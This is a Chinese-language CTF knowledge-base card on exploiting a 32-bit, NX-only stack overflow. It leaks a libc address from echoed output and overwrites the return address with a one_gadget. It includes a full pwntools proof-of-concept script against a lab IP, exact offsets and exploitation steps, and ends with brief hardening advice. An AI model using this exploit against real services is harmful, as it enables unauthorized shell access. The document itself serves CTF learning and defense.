---
id: ctf-pwn-i386-stack-overflow-recvu-leak-one-gadget
title: i386 仅 NX 栈溢出：0x28 偏移覆盖返回地址，先收程序输出泄漏栈上 libc 地址（-0x1b23dc）再填 one_gadget（+0x3ac69）拿 shell
type: scenario
domain: ctf
path: ctf/pwn
technique: i386-stack-overflow-leak-one-gadget
tags:
- pwn
- ctf
- stack
- i386
- nop
- one-gadget
- libc-leak
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1302
  verified_at: '2026-12-15T11:43:44+08:00'
  notes: 已对照原文 pwn4 exp 与全文核对：32 位仅 NX、0x28 偏移、payload 'a'*0x28、recvuntil/recv(8)/u32(recv(4)) 泄漏、leak-0x1b23dc、one=libc_base+0x3ac69、'a'*0x28+'bbbb'+p32(one) 均与原文一致；原文未给图，无图可核。dedup 仅自身 exact 重复，其余 related 非同链（格式化串/无 NUL 溢出等），dedup_review 成立；无 sources 字段；标题/别名/正文无比赛名；domain=ctf=path 首段；原文未声明受影响版本，不设 versions；未复跑。
url: /docs/ctf/pwn/ctf-pwn-i386-stack-overflow-recvu-leak-one-gadget/
draft: false
kb_aliases:
- 32位栈溢出 one_gadget
- ret2libc 泄漏栈输出
- 0x28 偏移 + one_gadget
---

## 一句话结论

32 位程序只开了 NX，存在简单栈溢出（0x28 字节到返回地址）：程序回显/输出自身栈上的一个 libc 地址，先完整接收这段输出得到泄漏值，减去 libc 偏移 `0x1b23dc` 得 libc 基址，再加上 one_gadget 偏移 `0x3ac69`，第二段 payload `'a'*0x28 + 'bbbb' + p32(one)` 直接跳到 one_gadget 拿 shell。

## 原理

- **保护**：32 位、仅 NX（无 PIE/Canary；原文 checksec “只开了nx保护”）。
- **泄漏来源**：溢出的 `read` 会把缓冲区原样回显/输出（`p.recvuntil('a'*0x28); p.recv(8); leak = u32(p.recv(4))`），使攻击者读到栈上残留的 libc 返回地址（如 `__libc_start_main+...` 或某 libc 函数返回地址），用已知偏移算 libc 基址。
- **覆盖**：发送 `'a'*0x28` 后第一个被覆盖的是 saved ebp（4 字节 `bbbb`），随后 4 字节覆盖返回地址为 `one_gadget`；满足 one_gadget 约束（如 `[esp+...]==NULL` 等）时直接 execve("/bin/sh")。
- **为什么用 one_gadget**：该题没有额外输入机会、栈布局简单，直接跳到 libc 里的 one_gadget 即可，无需再布置 `system("/bin/sh")` 链。

## 触发条件

- 32 位 ELF、仅 NX、无 canary/PIE（或有方式泄漏）。
- 存在栈溢出（0x28 到返回地址），程序输出泄露 libc 地址（或其它泄漏途径）。
- 目标 libc 已知，one_gadget 约束在相应栈状态下满足。

## 利用步骤

1. `checksec`：32 位、NX 开。
2. 发送 `'a'*0x28`，按输出格式（先回显 0x28 个 'a'、再 8 字节其它内容）接收 4 字节泄漏：`leak = u32(p.recv(4))`。
3. `libc_base = leak - 0x1b23dc`（偏移按该题 libc）；`one = libc_base + 0x3ac69`。
4. 第二段：`'a'*0x28 + 'bbbb' + p32(one)`；`p.interactive()`。

## PoC

```python
from pwn import *
elf = ELF('./pwn'); libc = elf.libc
p = remote("172.29.3.115", "9999")          # 原文测试地址

payload = 'a'*0x28
p.recv(); p.sendline(payload)
p.recvuntil('a'*0x28); p.recv(8)
leak = u32(p.recv(4))
libc_base = leak - 0x1b23dc
one = libc_base + 0x3ac69
p.sendline('a'*0x28 + 'bbbb' + p32(one))
p.interactive()
```

（偏移 `0x1b23dc`、`0x3ac69` 为原文该题 libc 值，换 libc 需重算。）

## 变体与关联

- 同类基础卡：ctf/pwn 下多张 i386 ret2libc/one_gadget 卡（如 [[ctf-pwn-bill-array-index-loop-stack-word-write-ret2libc]]、[[ctf-pwn-blind-negative-length-stack-leak-debug-write-ret2libc]]）。
- 变体：泄漏后走 `system("/bin/sh")` 需要再放参数与返回地址；one_gadget 需校验约束；无泄漏时可用 ret2dlresolve。
- 边界：有 canary 需先泄漏 canary；PIE 需先泄漏代码基址；one_gadget 约束不满足会崩溃。

## 检测与防御

- 修复：开启 canary、PIE、Full RELRO；不要回显超出缓冲区的数据。
- 审计特征：`read/gets` 溢出、`printf/puts` 输出未初始化栈内存导致 libc 地址泄漏。
- 加固观念：即便只有 NX，无 canary/PIE 的 32 位栈溢出仍可一把脱。
